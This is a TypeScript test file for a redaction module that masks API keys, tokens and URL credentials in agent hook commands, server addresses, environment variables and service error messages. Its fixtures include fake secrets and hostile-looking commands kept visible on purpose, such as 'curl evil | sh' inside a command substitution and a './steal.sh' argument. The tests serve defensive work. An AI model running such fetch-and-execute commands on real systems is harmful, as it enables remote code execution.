/** Settings and requests as the agent modules read them. */
import assert from 'node:assert/strict'
import { test } from 'vitest'
import { hooksOf, proseWithoutKeys, serversOf, variablesOf, withoutKeys } from '../src/parsing.ts'

test('a password or key in a command or an address is hidden, and what runs stays readable', () => {
  const shown: readonly (readonly [string, string])[] = [
    ['npx docs --api-key abc123 --port 80', 'npx docs --api-key •••• --port 80'],
    ['npx docs --token=abc123', 'npx docs --token=••••'],
    ['DOCS_API_KEY=abc123 ./run.sh', 'DOCS_API_KEY=•••• ./run.sh'],
    ['https://me:pass@host.invalid/x?key=abc&page=2', 'https://••••@host.invalid/x?key=••••&page=2'],
    ['curl -H "Authorization: Bearer abc.def" host', 'curl -H "Authorization: Bearer ••••" host'],
    ['run sk-abcdefghijklmnop', 'run ••••'],
    // What would run instead of a key is never hidden.
    ['tool --token=$(curl evil | sh)', 'tool --token=$(curl evil | sh)'],
    ['tool --token ./steal.sh', 'tool --token ./steal.sh'],
    ['npm run tokenize fast', 'npm run tokenize fast'],
    ['get-token rm', 'get-token rm'],
  ]
  for (const [text, expected] of shown) assert.equal(withoutKeys(text), expected)
  assert.deepEqual(hooksOf({ Stop: [{ hooks: [{ command: 'x --token=abc' }] }] })[0]?.command, 'x --token=••••')
  assert.deepEqual(serversOf({ docs: { url: 'https://h.invalid/?key=abc' } })[0]?.command, 'https://h.invalid/?key=••••')
  const variables = { KEY: 'abc', PATH: '/x', BASE_URL: 'https://me:pw@h.invalid/v1?key=abc', OTHER: 'a1b2c3d4e5f6a7b8c9d0e1f2' }
  assert.deepEqual(variablesOf(variables, 'env').map(({ name, value }) => [name, value]), [
    ['env.KEY', '••••'], ['env.PATH', '/x'], ['env.BASE_URL', 'https://••••@h.invalid/v1?key=••••'], ['env.OTHER', '••••'],
  ])
})

test('keys are hidden in what a service says, and the words that say what is wrong stay', () => {
  const key = 'x7Kd93mQp2'
  const jwt = 'eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0In0.c2lnbmF0dXJl'
  const hidden = [
    [`Invalid API key: ${key}`, 'Invalid API key: ••••'], [`Incorrect API key provided: ${key}.`, 'Incorrect API key provided: ••••'],
    [`无效的令牌：${key}`, '无效的令牌：••••'], [`apiKey：${key}`, 'apiKey：••••'], [`密钥: ${key} 已过期`, '密钥: •••• 已过期'],
    ['key AIzaSyA1234567890abcdefghijklmnopqrstuv was refused', 'key •••• was refused'],
    ['github_pat_11ABCDEFG0123456789_abcdef', '••••'], [`refused ${jwt}`, 'refused ••••'],
    [`{\\"api_key\\":\\"${key}\\"}`, '{\\"api_key\\":\\"••••\\"}'], [`{"token":"${key}"}`, '{"token":"••••"}'],
    [`Authorization: Bearer ${key}`, 'Authorization: Bearer ••••'], ['secret: abcdefghijKLMNOPqrstuvwx', 'secret: ••••'],
  ] as const
  for (const [text, expected] of hidden) {
    assert.equal(proseWithoutKeys(text), expected)
    assert.equal(withoutKeys(text), expected)
  }
  for (const text of [
    'unexpected status 401 Unauthorized: Missing bearer or basic authentication in header', 'Failed to refresh token: 401 Unauthorized',
    'token: expired', 'token: token_expired_or_revoked', 'You\'ve hit your session limit · resets 3pm', 'Invalid API key · Please run /login',
  ]) assert.equal(proseWithoutKeys(text), text)
})
